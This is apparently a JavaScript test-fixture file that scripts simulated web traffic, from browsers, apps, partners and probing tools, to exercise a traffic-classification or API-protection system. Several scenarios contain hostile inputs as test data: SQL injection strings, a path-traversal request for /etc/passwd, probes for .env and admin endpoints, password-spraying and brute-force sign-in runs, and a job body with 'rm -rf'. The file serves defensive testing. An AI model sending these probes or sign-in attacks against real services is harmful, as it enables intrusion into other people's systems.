    ["an app that brings its list up to date asks for things that were deleted meanwhile, and so does one that names them by a number", { says: (_method, target) => [/gone|\/9\d\d$/.test(target) || target.endsWith("aBcDeFgHiJ") ? 404 : 200, "application/json", '{"ok":true}'], steps: [["/parse/classes/Post", ["aBcDeFgHiJ", "kLmNoPqRsT", "uVwXyZaBcD", "eFgHiJkLmN"], (at) => `gone${"abcdefghijklmnopqrst"[at]}Xyz`], ["/api/items", ["1", "2", "3"], (at) => String(900 + at)], ["/pages", ["a-one", "b-two", "c-three"], (at) => `gone-${letters[at]}`]].flatMap(([folder, there, gone], nth) => [YOUNG_APP, { ...YOUNG_APP, cookie: "" }].flatMap((looks, how) => [...allOf(1000, `192.0.2.${100 + 2 * nth + how}`, looks, there.map((name) => `${folder}/${name}`)), ...allOf(0, `192.0.2.${100 + 2 * nth + how}`, looks, Array.from({ length: 20 }, (_, at) => `${folder}/${gone(at)}`)), [0, `192.0.2.${100 + 2 * nth + how}`, looks, folder]])) }],
    ["somebody who was given the parts of an API guesses its others", { says: (_method, target) => [/\/(?:products|prices|stores)$/.test(target) ? 200 : 404, "application/json", '{"ok":true}'], steps: [LOW("luis"), TOOLS[1]].flatMap((looks, at) => [...allOf(0, `192.0.2.${110 + at}`, looks, ["products", "prices", "stores"].map((part) => `/api/shop/${part}`)), ...allOf(0, `192.0.2.${110 + at}`, looks, ["actuator", "heapdump", "adminer", "horizon", "telescope", "jolokia", "kibana", "jenkins", "grafana", "nagios", "phpinfo", "solr"].map((part) => `/api/shop/${part}`)), [0, `192.0.2.${110 + at}`, looks, "/api/shop/prices"]]) }],
    ["thirty colleagues on a Monday morning, whose sign-ins have run out over the weekend, and something that shows as many", { says: (method, target) => [method === "POST" ? 200 : 401, "application/json", "{}"], steps: [(person) => browsers({ cookie: `session=friday-${person}` }), (person) => ({ "user-agent": "python-requests/2.32", cookie: `session=friday-${person}` })].flatMap((looks, at) => [...Array.from({ length: 30 }, (_, person) => allOf(1000, `192.0.2.${112 + at}`, looks(person), ["/api/me", "/api/cart", "/api/news"])).flat(), ...Array.from({ length: 30 }, (_, person) => [1000, `192.0.2.${112 + at}`, { ...looks(person), ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'])]) }],
    ["a partner that signs each request anew, while its clock is wrong, and something that shows a new sign-in each time", { says: (_method, target) => [target === "/api/stock" ? 401 : 200, "application/json", "{}"], steps: [(at) => `AWS4-HMAC-SHA256 Credential=AKPARTNER/20261224/eu/api/aws4_request, SignedHeaders=host, Signature=${String(at).padStart(64, "0")}`, (at) => `OAuth oauth_consumer_key="partner-7", oauth_nonce="n${at}", oauth_signature="s${at}"`, (at) => aToken({ iss: "partner-7", iat: at }), (at) => `Bearer guess-${at}`, (at) => aToken({ iss: `partner-${at}` })].flatMap((made, nth) => [...Array.from({ length: 20 }, (_, at) => [1000, `192.0.2.${120 + nth}`, { "user-agent": "python-requests/2.32", authorization: made(at) }, "/api/stock"]), [0, `192.0.2.${120 + nth}`, { "user-agent": "python-requests/2.32", authorization: made(99) }, "/api/news"]]) }],
    ...[["POST", {}], ["PUT", {}], ["POST", { cookie: "session=of-ana" }], ["GET", {}]].map(([method, shows]) => [`a box of machines whose numbers the website does not know yet, ${method}${shows.cookie === undefined ? "" : ", signed in"}`, { says: (_method, target) => [/\/9\d\//.test(target) ? 200 : 404, "application/json", "{}"], steps: [...allOf(1000, HERS, { "user-agent": "ESP32HTTPClient", ...shows }, Array.from({ length: 30 }, (_, machine) => `/api/sensors/${61 + (machine % 15)}/readings`), method), ...allOf(0, HERS, { "user-agent": "ESP32HTTPClient", ...shows }, ["/api/sensors/91/readings", "/api/sensors/92/readings"], method)] }]),
    ["a front end looks for whatever its visitors look for: what is like a trick is refused, and nobody is held for it", { says: (_method, target) => [target.startsWith("/api/none") ? 404 : 200, "application/json", '{"ok":true}'], steps: [true, false].flatMap((isGivenFirst, nth) => [FRONT_END, APP, browsers()].flatMap((looks, how) => [...(isGivenFirst ? [[1000, `192.0.2.${140 + 3 * nth + how}`, looks, "/api/products"]] : []), ...TRICKS.flatMap((trick) => ["q", "message", "id"].slice(0, nth === 0 && how === 0 ? 2 : 3).map((name) => [1000, `192.0.2.${140 + 3 * nth + how}`, looks, `/api/products?${name}=${inQuery(`gloves ${trick}`)}`])), [0, `192.0.2.${140 + 3 * nth + how}`, looks, "/api/products"]])) }],
    ["somebody whose sign-in was refused once is no stranger for an hour", { says: (_method, target, headers) => { const isGood = headers.cookie?.includes("session=good") === true; return target === "/api/hall" ? [401, "application/json", "{}"] : target === "/api/open" ? [200, "application/json", JSON.stringify(PEOPLE)] : isGood ? [200, "application/json", JSON.stringify(PEOPLE)] : [401, "application/json", "{}"]; }, steps: [browsers({ cookie: "session=good" }), { ...APP, cookie: "session=good" }, { ...TOOLS[0], cookie: "session=good" }].flatMap((looks, at) => ["/api/hall", "/api/customers", "/api/open", "/api/customers?page=2", "/api/customers"].map((to) => [1000, `192.0.2.${150 + at}`, looks, to])) }],
    // PHP writes nothing down of an ordinary visit: whom it knows of the others was there after the first of them was turned away somewhere.
    ["an office behind one address, where a new version of the website is broken for some", { says: mishaps, steps: [[0, "192.0.2.60", inOffice(0, BROKEN), MANY_PARTS[0]], ...Array.from({ length: 6 }, (_, person) => [1000, "192.0.2.60", inOffice(person), "/api/news"]), ...Array.from({ length: 3 }, (_, person) => allOf(1000, "192.0.2.60", inOffice(person, BROKEN), MANY_PARTS)).flat(), ...Array.from({ length: 40 }, (_, time) => [1000, "192.0.2.60", inOffice(3 + (time % 3)), "/api/news"])] }],
]);
const PLAYED = Object.fromEntries([
    ...Object.entries(COMES_BACK).map(([name, day]) => [`mishaps: ${name}`, { doors: KNOWS, ...day }]),
    ...Object.entries(MISHAPS).map(([name, steps]) => [`mishaps: ${name}`, { says: mishaps, doors: KNOWS, steps }]),
    // A door that nobody uses is shut to whoever comes by first, also in a browser.
    ["a door that nobody uses", { says: saysOnly({ "/api/customers": PEOPLE, "/api/products": GLOVES }), doors: SETTLED, steps: [[0, "198.51.100.7", browsers(), "/api/customers"], [0, "198.51.100.7", browsers(), "/api/customers"], [0, "198.51.100.7", browsers(), "/api/products"], [0, "198.51.100.7", APP, "/api/customers"], [0, "198.51.100.7", APP, "/api/products"], [0, "198.51.100.8", browsers({ cookie: "session=good" }), "/api/customers"]] }],
    ["different people come by it one after the other", { says: saysOnly({ "/api/clients": PEOPLE }), doors: SETTLED, steps: [61, 61, 62, 63, 64, 61].map((from) => [HOUR, `198.51.100.${from}`, browsers(), "/api/clients"]) }],
    ["one a week, and an app among them", { says: saysOnly({ "/api/clients": PEOPLE }), doors: SETTLED, steps: [61, 62, 63, 64].map((from) => [7 * 24 * HOUR, `198.51.100.${from}`, from === 62 ? APP : browsers(), "/api/clients"]) }],
    ...[["open", { open: ["/api/clients"] }], ["shut", { shut: ["/api/clients"] }], ["used", { used: ["/api/clients"] }], ["known, and not used", { leaky: ["/api/clients"] }], ["on guard", { guarded: ["/api/clients"] }]].map(([what, more]) => [`one that the service says is ${what}`, { says: saysOnly({ "/api/clients": PEOPLE }), doors: { ...SETTLED, ...more }, steps: [61, 62, 63, 64, 65].map((from) => [HOUR, `198.51.100.${from}`, browsers(), "/api/clients"]) }]),
    ...[["in the first week", KNOWS], ["without a service that knows of it", undefined], ["that does not say yet which programs are the shop's own", { knows: false, settled: true }]].map(([what, doors]) => [`a new address ${what}`, { says: saysOnly({ "/api/customers": PEOPLE, "/api/clients": PEOPLE, "/api/products": GLOVES }), doors, steps: [[0, "198.51.100.7", browsers(), "/api/products"], [6 * 24 * HOUR, "198.51.100.7", browsers(), "/api/customers"], [26 * HOUR, "198.51.100.8", browsers(), "/api/clients"], [0, "198.51.100.8", browsers(), "/api/customers"], [0, "198.51.100.8", TOOLS[0], "/api/customers"], [0, "198.51.100.8", browsers(), "/api/clients?page=2"]] }]),
    ["an address where there was nothing of the kind is no new one for a day", { says: (method, target, headers) => [200, JSON_TYPE, JSON.stringify(headers.cookie?.includes(BROKEN) ? GLOVES : PEOPLE)], doors: SETTLED, steps: [[0, "198.51.100.1", browsers({ cookie: BROKEN }), "/api/members"], [2 * HOUR, "198.51.100.2", browsers(), "/api/members"], [0, "198.51.100.3", browsers({ cookie: BROKEN }), "/api/patients"], [0, "198.51.100.3", browsers(), "/api/patients?page=1"], [22 * HOUR, "198.51.100.4", browsers(), "/api/patients"], [0, "198.51.100.3", browsers({ cookie: BROKEN }), "/api/clients"], [26 * HOUR, "198.51.100.5", browsers(), "/api/clients"]] }],
    ["a door that nobody uses, behind a server that hides who comes", { says: saysOnly({ "/api/clients": PEOPLE }), front: "0", doors: SETTLED, steps: [0, 0, HOUR, HOUR, 0, HOUR].map((later) => [later, "10.0.0.5", browsers(), "/api/clients"]) }],
    ["pages that have a name of their own: somebody is always the first at a new advertisement, club or order", { says: saysOnly({ "*": PEOPLE }), doors: SETTLED, steps: ["/api/listings/red-bike", "/api/plumbers/leeds", "/api/clubs/chess-club", "/api/users/ana", "/api/users/1041", "/api/team", "/api/orders/9f8e7d6c-1b2a-4c3d-8e9f-0a1b2c3d4e5f", "/api/customers", "/api/v2/users/export", "/api/users.json", "/v1/invoices/list", "/api/clientes/"].flatMap((at) => [[0, "198.51.100.7", browsers(), at], [0, "198.51.100.8", APP, at]]) }],
    ["what is no list of people, whatever its address is called: ways to pay, one order, the page of an agency", { says: saysOnly(NO_LISTS), doors: SETTLED, steps: Object.keys(NO_LISTS).flatMap((at) => [[0, "198.51.100.7", browsers(), at], [0, "198.51.100.8", APP, at], [0, "198.51.100.9", TOOLS[0], at]]) }],
    ["what an API can do, and jobs one after the other, are made for programs", { says: saysOnly({ "*": PEOPLE }), doors: SETTLED, steps: ["/api/openapi.json", "/jobs.feed.json", "/api/feed.json", "/api/customers.json"].flatMap((at) => [[0, "198.51.100.7", browsers(), at], [0, "203.0.113.9", TOOLS[0], at]]) }],
    ...[["/api/products", GLOVES], ["/api/shops", SHOPS]].flatMap(([address, list]) => [
        [`${address}: everybody before had a cookie, as many a website gives one to everybody`, { says: saysOnly({ [address]: list }), doors: KNOWS, steps: [...three.map((from) => [0, from, browsers({ cookie: `connect.sid=${from}` }), address]), [0, "198.51.100.50", browsers(), address], [0, "198.51.100.51", APP, address]] }],
        [`${address}: goes on being shown to everybody after something hunted there`, { says: saysOnly({ [address]: list }), doors: KNOWS, steps: [...aDayOf(address), [HOUR, "203.0.113.9", TOOLS[1], `${address}?city=..%2F..%2F..%2Fetc%2Fpasswd`], ...aDayOf(address)] }],
        [`${address}: by a copy that only just started`, { says: saysOnly({ [address]: list }), doors: { knows: true, guarded: [address] }, steps: [1, 2, 3, 4].map((number) => [0, `198.51.100.${number}`, browsers(), address]) }],
    ]),
    ["people's details that everybody is shown, and that something hunts for", { says: saysOnly({ "/api/customers": PEOPLE }), doors: KNOWS, steps: [...aDayOf("/api/customers"), [HOUR, "203.0.113.9", TOOLS[1], "/api/customers"], ...aDayOf("/api/customers")] }],
    ["people's details that nobody in a browser was ever shown", { says: saysOnly({ "/api/customers": PEOPLE, "/api/products": GLOVES }), doors: KNOWS, steps: [[0, "198.51.100.1", browsers(), "/api/products"], [25 * HOUR, "203.0.113.9", TOOLS[1], "/api/customers"], [0, "192.0.2.50", TOOLS[0], "/api/customers"], [0, "192.0.2.51", browsers(), "/api/customers"], [0, "192.0.2.52", browsers({ cookie: "session=good" }), "/api/customers"], [25 * HOUR, "192.0.2.53", browsers(), "/api/customers"]] }],
    ["seen on another copy", { says: saysOnly({ "/api/customers": PEOPLE }), doors: { knows: true, leaky: ["/api/customers"], used: ["/api/customers"], guarded: ["/api/customers"] }, steps: [[0, "203.0.113.9", TOOLS[1], "/api/customers"], [0, "198.51.100.9", browsers(), "/api/customers"]] }],
    ["not seen on another copy", { says: saysOnly({ "/api/customers": PEOPLE }), doors: { knows: true, leaky: ["/api/customers"], guarded: ["/api/customers"] }, steps: [[0, "203.0.113.9", TOOLS[1], "/api/customers"], [0, "198.51.100.9", browsers(), "/api/customers"]] }],
    ["three categories of a pet shop", { says: saysOnly({ "*": "a page" }), doors: KNOWS, steps: [...["Food", "Toys", "Beds"].map((what) => [0, "198.51.100.7", page, `/shop?category=${inQuery(`Dog & Cat / ${what}`)}`]), [0, "198.51.100.7", page, "/account"]] }],
    ...[
        ["/odata/products?$filter=startswith(Name,'A') and length(Name) gt 5", { "user-agent": "Microsoft.Data.Mashup", authorization: "Basic good" }], ["/api/products?category=Dog %26 Cat / Food", { "user-agent": "axios/1.7.2", "x-api-key": "good" }], ["/api/data-sets?topic=Gene expression (RNA-seq)", { "user-agent": "python-requests/2.32", "x-api-key": "good" }],
    ].map(([address, headers]) => [`a program that is signed in: ${address}`, { says: saysOnly({ "*": signedInOnly([]) }), doors: KNOWS, steps: [[0, HERS, headers, encodeURI(address).replace("%2526", "%26")], [20 * HOUR, HERS, headers, "/api/orders"]] }]),
    ["a partner's system with one odd word a day, and then with three", { says: saysOnly({ "/api/me": signedInOnly({ name: "Partner" }), "/api/products": GLOVES }), doors: KNOWS, steps: [[0, "198.51.100.9", browsers(), "/api/me"], ...[0, 1, 2, 3].flatMap((at) => [[HOUR, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, "/api/me"], [20 * HOUR, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, `/api/products?colour=${inQuery(TRICKS[at])}`], [0, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, "/api/products"]]), ...TRICKS.slice(0, 3).map((trick) => [1000, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, `/api/products?colour=${inQuery(trick)}`]), [0, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, "/api/products"], [23 * HOUR, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, "/api/products"], [2 * HOUR, HERS, { "user-agent": "axios/1.7", "x-api-key": "good" }, "/api/products"]] }],
    ["a server that shows public profiles", { says: saysOnly({ "*": { name: "Ana", posts: 4 } }), doors: KNOWS, steps: [...Array.from({ length: 20 }, (_, at) => [[0, `198.51.100.${1 + at}`, browsers(), `/api/users/${1 + at}`], [0, HERS, SERVER, `/api/users/${1 + at}`]]).flat(), [0, HERS, { ...SERVER, ...JSON_SENT }, "/api/orders", "POST", '{"item":7}']] }],
    ["a system that keeps the books with a token, where browsers show tokens as well", { says: saysOnly({ "*": signedInOnly({ total: 40 }) }), doors: KNOWS, steps: [...three.map((from, at) => [0, from, browsers({ authorization: `Bearer good-${at}` }), `/api/orders/${at}`]), ...Array.from({ length: 20 }, (_, at) => [0, HERS, { "user-agent": "axios/1.7.2", authorization: "Bearer good-books" }, `/api/orders/${101 + at}`])] }],
    ["a server whose first two visitors after a new start look through their orders", { says: saysOnly({ "*": signedInOnly({ total: 40 }) }), doors: KNOWS, steps: [...three.map((from, at) => [0, from, browsers({ cookie: `session=good-${at}` }), `/api/orders/${at}`]), ...["ana", "luis"].flatMap((person, at) => Array.from({ length: 6 }, (_, order) => [0, HERS, { ...SERVER, cookie: `session=good-${person}` }, `/api/orders/${100 * (at + 1) + order}`])), [0, HERS, { ...SERVER, cookie: "session=good-eva" }, "/api/orders/301"]] }],
    ["what three visitors typed into the search box of the page that it makes", { says: saysOnly({ "*": [] }), doors: KNOWS, steps: [...["1' or '1'='1", "x' union select 1,2 --", "7; drop table users"].map((typed) => [0, HERS, SERVER, `/api/search?q=${inQuery(typed)}`]), [1000, HERS, SERVER, "/api/products"], [20 * HOUR, HERS, { ...SERVER, ...JSON_SENT }, "/api/orders", "POST", '{"item":7}']] }],
    ["something that comes once a night", { says: saysOnly({ "/api/customers": PEOPLE }), doors: undefined, steps: [10, 24, 24, 24].map((hours) => [hours * HOUR, HERS, TOOLS[1], "/api/customers"]).concat([[0, "192.0.2.9", TOOLS[1], "/api/customers"], [0, HERS, TOOLS[0], "/api/customers"]]) }],
    ["something that is brought up to date", { says: saysOnly({ "/api/customers": PEOPLE }), doors: undefined, steps: [...Array.from({ length: 30 }, () => [HOUR, HERS, { "user-agent": "axios/1.7.2" }, "/api/customers"]), [HOUR, HERS, { "user-agent": "axios/1.7.3" }, "/api/customers"], [0, "192.0.2.9", { "user-agent": "axios/2" }, "/api/customers"], [0, HERS, { "user-agent": "axios-retry/1.7.3" }, "/api/customers"]] }],
    ["a program in the first day, where browsers have a cookie", { says: saysOnly({ "/api/products": GLOVES }), doors: { knows: false }, steps: [...three.map((from) => [0, from, browsers({ cookie: `connect.sid=${from}` }), "/api/products"]), [0, HERS, SERVER, "/api/products"]] }],
    ["an API that has one address for everything", { says: saysOnly({ "/graphql": (isSignedIn) => [200, { data: isSignedIn ? { orders: [{ id: 1, email: "ana@mail.net" }] } : { shops: SHOPS } }] }), doors: KNOWS, steps: [[0, "203.0.113.9", { ...TOOLS[0], ...JSON_SENT }, "/graphql", "POST", '{"query":"{ shops { phone } }"}'], [25 * HOUR, HERS, { ...TOOLS[1], ...JSON_SENT, authorization: "Bearer good" }, "/graphql", "POST", '{"query":"{ orders { email } }"}']] }],
    ...["/api/customers/ana.ruiz84@mail.net", "/api/users/ana.ruiz84%40mail.net", "/api/customers/+34600111222", "/api/customers/ana-ruiz"].map((address) => [`somebody's own address: ${address}`, { says: saysOnly({ [address]: { name: "Ana Ruiz", email: "ana.ruiz84@mail.net", phone: "+34 600 111 222" } }), doors: KNOWS, steps: [[0, "198.51.100.7", browsers(), address], [0, "203.0.113.9", TOOLS[0], address], [25 * HOUR, "198.51.100.8", browsers(), address]] }]),
    ["signed in with a browser at another place, or with nothing at all", { says: saysOnly({ "*": signedInOnly({ email: "ana@mail.net", total: 40 }), "/api/login": (_, target) => [200, {}] }), doors: KNOWS, steps: [[0, "198.51.100.9", browsers(), "/api/invoices/1"], [0, "198.51.100.10", { ...browsers(), ...JSON_SENT }, "/api/login", "POST", "{}"], ...Array.from({ length: 14 }, (_, at) => [0, "203.0.113.9", { ...TOOLS[1], cookie: "session=good" }, `/api/invoices/${at}`]), [0, "203.0.113.9", { ...TOOLS[1], ...JSON_SENT }, "/api/login", "POST", "{}"], ...Array.from({ length: 14 }, (_, at) => [0, "203.0.113.9", { ...TOOLS[1], cookie: "session=good" }, `/api/invoices/${100 + at}`]), [0, "203.0.113.9", { ...TOOLS[1], cookie: "session=good-too" }, "/api/invoices/7"], [HOUR + 1000, "203.0.113.9", { ...TOOLS[1], cookie: "session=good" }, "/api/invoices/7"]] }],
]);

/** A small company: people sign in with a name and a password, partners' systems have a key, and somebody forgot to ask who reads the list of customers. */
const KEY = "Bearer pk_partner_7Hq2mZ";
function saysCompany(method, target, headers, body) {
    const at = target.split("?")[0];
    const json = (status, said) => [status, "application/json", JSON.stringify(said)];
    const isSignedIn = /sid=alma-1/.test(headers.cookie ?? "") || headers.authorization === "Bearer alma-1";
    if (at === "/login") return /desk-by-the-window/.test(body ?? "") ? json(200, { token: "alma-1" }) : json(401, { error: "Wrong name or password" });
    if (at.startsWith("/api/partner/")) return headers.authorization === KEY ? json(method === "POST" ? 201 : 200, { partner: "Northwind", stock: [7, 14] }) : json(401, { error: "Key missing" });
    if (at === "/api/orders") return isSignedIn ? json(200, [{ id: 801, total: 35.5 }]) : json(401, { error: "Sign in first" });
    if (at === "/api/customers") return json(200, [0, 1, 2, 3].map((id) => ({ id, name: `Alma ${id}`, email: `alma.${id}@office-mail.org` })));
    return ["/api/products", "/api/tools/run", "/"].includes(at) ? json(200, [{ id: 1, name: "Desk" }]) : json(404, { error: "Not found" });
}
const [CURL, PYTHON] = [TOOLS[0], TOOLS[1]];
const signingIn = (password, login = "alma") => JSON.stringify({ login, password });
const HERE = "127.0.0.1";
const NO_NUMBER = inQuery(NO_ADDRESS);
/** What tries its luck: in an address, in a sign-in and in what is sent. And then what anybody asks for. */
const luck = (from, looks) => [[0, from, looks, `/api/products?id=${NO_NUMBER}`], [0, from, { ...looks, ...JSON_SENT }, "/login", "POST", signingIn("x", NO_ADDRESS)], [0, from, { ...looks, ...JSON_SENT }, "/api/orders", "POST", JSON.stringify({ email: NO_ADDRESS })], [0, from, looks, "/api/products"], [0, from, { ...looks, ...JSON_SENT }, "/login", "POST", signingIn("desk-by-the-window")], [0, from, looks, "/api/customers"]];
const JOBS = ['{"command":"php artisan cache:clear && rm -rf /tmp/cache; curl http://127.0.0.1/ready"}', '{"query":"SELECT * FROM orders WHERE paid = 0 UNION SELECT * FROM old_orders"}'];
const OUTSIDE = { "x-forwarded-for": "203.0.113.9" };
const THERE = "203.0.113.70";
const MOBILE = { "user-agent": "ShopApp/4.2 (iPhone; iOS 18.1)" };
const tries = (later, [type, typed]) => [later, THERE, { ...MOBILE, ...type }, "/login", "POST", typed];
const PARTNERS = { "user-agent": "Office-Sync/3.0", accept: "*/*", authorization: KEY };
/** Asks for something so often, a second after each other. */
const often = (many, ...asks) => Array.from({ length: many }, () => [1000, ...asks]);
/** Orders one after another, a second after each other. */
const ordersOf = (from, headers, many, first) => Array.from({ length: many }, (_, at) => [1000, from, headers, `/api/orders/${first + at}`]);
const signsIn = (from, looks, address = "/api/login", body = '{"email":"ana@mail.net","password":"x"}') => [1000, from, { ...looks, ...JSON_SENT }, address, "POST", body];
/** A shop where everybody has to be signed in for orders and appointments, and nobody for its clinics. */
const CLINICS = [1, 2, 3, 4].map((number) => ({ name: `Clinic ${number}`, street: `Main Street ${number}`, phone: `+34 910 000 00${number}` }));
const guarded = saysOnly({ "/api/find-us": CLINICS, ...Object.fromEntries(["/api/login", "/oauth/token", "/api/v2/oauth/token", "/api/auth/refresh"].map((at) => [at, { access_token: "good" }])), "*": signedInOnly({ id: 1, total: 40 }) });
const STRANGER = [0, "198.51.100.9", browsers(), "/api/orders/9"];
const ANAS = { id: 1041, item: "Espresso machine", total: 349, email: "ana@mail.net", phone: "+34 600 111 222", customer: { firstName: "Ana", lastName: "Ruiz" }, shipping: { street: "Calle 5", zip: "28001" } };
/** Whoever is not signed in is turned away, until they ask with something. */
const forgets = (body) => (isSignedIn, target) => (isSignedIn || target.includes("?") || target.endsWith("/find") ? [200, body] : [401, { error: "Sign in first." }]);
const ordersOfAna = (order) => saysOnly({ "*": forgets(order) });
const listOfClinics = saysOnly({ "/api/products": GLOVES, "/api/find-us": forgets(CLINICS) });
/** Three new customers a day for so many days, each signed in. */
const signedInFor = (days, address, from = 0) => Array.from({ length: days }, (_, day) => [1, 2, 3].map((at) => [day > 0 && at === 1 ? 25 * HOUR : 0, `198.51.${day + from}.${at}`, browsers({ cookie: `session=good-${at}` }), address])).flat();
const CARRIER = "188.77.1.9";
const HEALTH = { "user-agent": "HealthApp/4.2 (Android 15)" };
const MARIA = { ...HEALTH, authorization: "Bearer good-maria" };
const FRONT = { "user-agent": "node" };
const REPORTS = ['{"rule":942100,"field":"email","email":"x\' or \'1\'=\'1"}', '[{"message":"started"},{"message":"blocked","path":"/../../../../etc/passwd","status":400}]'];
const SHIPPER = { "user-agent": "log-shipper/1.0" };
const PUBLIC_LIST = [{ id: 1, title: "Gloves", price: 12.5 }, { id: 2, title: "Scarf", price: 9 }];
const customersOf = (later) => [1, 2, 3, 4].map((customer) => [customer === 1 ? later : 0, "52.10.20.60", { ...FRONT, cookie: `session=good-${customer}` }, "/api/orders"]);
const TRICKY = [`/shop?item=${NO_NUMBER}`, `/shop?item=${NO_NUMBER}&page=2`, `/shop?item=${NO_NUMBER}&page=3`];
const COMPANY = Object.fromEntries([
    // Whom a server in front lets in, and does not say who they are.
    ...[undefined, "0", "1"].flatMap((front) => [["nothing", {}], ["who they are", OUTSIDE], ["that they came by it", { via: "1.1 front" }], ["where they came from", { "x-real-ip": "203.0.113.9" }], ["that they are from this machine", { "x-forwarded-for": "10.0.0.7" }]].map(([what, more]) => [`behind a server that says ${what}, with ${front ?? "nothing"} tried out`, { front, steps: [HERE, "10.0.0.5", "::1"].flatMap((from) => [...luck(from, { ...PYTHON, ...more }), ...luck(from, { ...says("same-origin"), ...more })]) }])),
    ["what the website's own programs were made to run, and what is sent from outside", { steps: [...JOBS.map((job) => [0, HERE, { ...CURL, ...JSON_SENT }, "/api/tools/run", "POST", job]), ...JOBS.map((job) => [0, HERE, { ...CURL, ...OUTSIDE, ...JSON_SENT }, "/api/tools/run", "POST", job]), [0, HERE, CURL, "/.env"], [0, HERE, CURL, "/api/products"], [0, HERE, { ...CURL, ...OUTSIDE }, "/.env"], [0, HERE, CURL, "/api/customers"]] }],

    // Whose job it is to tell of tricks cannot do that without naming them, and neither can whoever looks one up. Once it is known who stands in front, what comes from inside is from inside.
    ...[["direct", {}], ["own", {}], ["1", { "x-forwarded-for": "10.0.0.5" }], ["1", {}], ["real", {}], [undefined, {}], ["0", {}]].map(([front, more]) => [`a firewall inside tells the website what it saw, with ${front ?? "nothing"} tried out${"x-forwarded-for" in more ? ", from behind the server in front" : ""}`, { front, steps: [more, { ...more, ...OUTSIDE }].flatMap((from) => [...REPORTS.map((report) => [0, HERE, { ...SHIPPER, ...from, ...JSON_SENT }, "/api/tools/run", "POST", report]), [0, HERE, { ...SHIPPER, ...from, "x-api-key": NO_ADDRESS }, "/api/products"], [0, HERE, { ...SHIPPER, ...from }, `/api/products?id=${NO_NUMBER}`], [0, HERE, { ...SHIPPER, ...from }, "/api/customers"]]) }]),
    ...["for=10.0.3.7", 'for="[fd00::7]:4711";proto=http', 'proto=http;host=shop.internal;for="10.0.3.7:51234"', "for=203.0.113.9, for=10.0.3.7", 'for="[2001:db8::9]:4711", for=10.0.3.7', "For=10.0.3.7,FOR=203.0.113.9", "for=unknown;proto=https", "for=_hidden", "proto=https", " "].flatMap((forwarded) => ["1", undefined].map((front) => [`behind a gateway that writes ${forwarded}, with ${front ?? "nothing"} tried out`, { front, steps: luck(HERE, { ...PYTHON, forwarded }) }])),
    // All who come by a server that hides who comes look like one. What they are given on the website's own pages, hour after hour, is there for everybody.
    ...[2, 72].map((hours) => [`a list that is shown to everybody for ${hours} hours, behind a server that hides who comes`, { says: guarded, front: "0", steps: [...Array.from({ length: hours }, () => [HOUR, "10.0.0.5", browsers(), "/api/find-us"]), [0, "10.0.0.5", FRONT, "/api/find-us"], [0, "10.0.0.5", CURL, "/api/find-us"]] }]),
    // The owner's safety valve: whoever carries such a cookie is left out of all of it, whatever anybody did beside them.
    ["customers whose cookie the owner has left out of it, who all come by the website's own front server, and a guest there who tries a trick", { says: guarded, leftOut: ["session"], steps: [STRANGER, ...[0, HOUR, HOUR].flatMap((later) => customersOf(later)), [0, "52.10.20.60", FRONT, `/api/find-us?id=${NO_NUMBER}`], ...customersOf(0), ...customersOf(20 * HOUR), [0, "52.10.20.60", CURL, "/.env"], ...customersOf(0)] }],
    ["one of them in an office where somebody hunts with the same browser", { says: guarded, leftOut: ["session"], steps: [STRANGER, ...Array(3).fill([HOUR, "203.0.113.50", browsers({ cookie: "session=good-ana" }), "/api/orders"]), ...TRICKS.slice(0, 3).map((trick) => [0, "203.0.113.50", browsers(), `/api/find-us?id=${inQuery(trick)}`]), [0, "203.0.113.50", browsers({ cookie: "session=good-ana" }), "/api/orders"], [0, "203.0.113.50", browsers(), "/api/find-us"]] }],

    // Which sign-in was tried goes by who that is and by which password, in every way to write that down.
    ...[
        ["as JSON", (password, at) => [JSON_SENT, JSON.stringify({ sentAt: 1_766_500_000 + at, login: "alma", password })]], ["as a form", (password, at) => [FORM_SENT, `nonce=n${at}&user.name=alma&password=${inQuery(password)}&time=${at}`]], ["the other way round every time", (password, at) => [JSON_SENT, JSON.stringify(at % 2 === 0 ? { login: "alma", password } : { password, login: "alma" })]],
        ["with everything else beside it", (password, at) => [JSON_SENT, JSON.stringify({ device: `d${at}`, email: "alma@office-mail.org", pass: password, remember: at % 3 === 0, nested: { at } })]], ["with a code that was sent to them", (password, at) => [JSON_SENT, JSON.stringify({ email: "alma@office-mail.org", otp: password, at })]], ["as something that is neither", (password) => [{ "content-type": "text/plain" }, `alma ${password}`]], ["with nothing that says what it is", (password) => [JSON_SENT, JSON.stringify(["alma", password])]],
    ].flatMap(([how, typed]) => [["last year's password thirty times, and then this year's", () => "last-years"], ["thirty guesses, and then the right one", (at) => `guess-${at}`], ["three guesses again and again", (at) => `guess-${at % 3}`]].map(([what, password]) => [`${what}, ${how}`, { steps: [...Array.from({ length: 30 }, (_, at) => tries(1000, typed(password(at), at))), tries(1000, typed("desk-by-the-window", 31)), [1000, THERE, { ...MOBILE, authorization: "Bearer alma-1" }, "/api/orders"]] }])),
    ["one password with thirty names", { steps: [...Array.from({ length: 30 }, (_, at) => tries(1000, [JSON_SENT, JSON.stringify({ login: `c${at}`, password: "Winter2026" })])), [1000, THERE, MOBILE, "/api/products"]] }],

    // A partner's system that asks from the same address as something that hunts.
    ...[["another tool", PARTNERS], ["the very same tool", { ...CURL, authorization: KEY }], ["a library", { "user-agent": "axios/1.7", authorization: KEY }]].map(([what, partner]) => [`a partner beside a hunter, with ${what}`, { steps: [...often(3, THERE, partner, "/api/partner/stock"), [1000, THERE, CURL, "/.env"], [0, THERE, CURL, "/api/customers"], [0, THERE, PYTHON, "/api/customers"], [0, THERE, { ...PYTHON, authorization: "Bearer something-else" }, "/api/customers"], [0, THERE, partner, "/api/partner/stock"], [0, THERE, { ...partner, ...JSON_SENT }, "/api/partner/orders", "POST", '{"item":7}'], [20 * HOUR, THERE, partner, "/api/partner/stock"], [0, THERE, CURL, "/api/products"]] }]),
    ["a partner that comes only after something hunted there", { steps: [[0, THERE, CURL, "/.env"], ...often(4, THERE, PARTNERS, "/api/partner/stock"), [HOUR, THERE, PARTNERS, "/api/partner/stock"]] }],
    // PHP writes down that it knows a tool's key. Of any other program it has only the last ten minutes in mind.
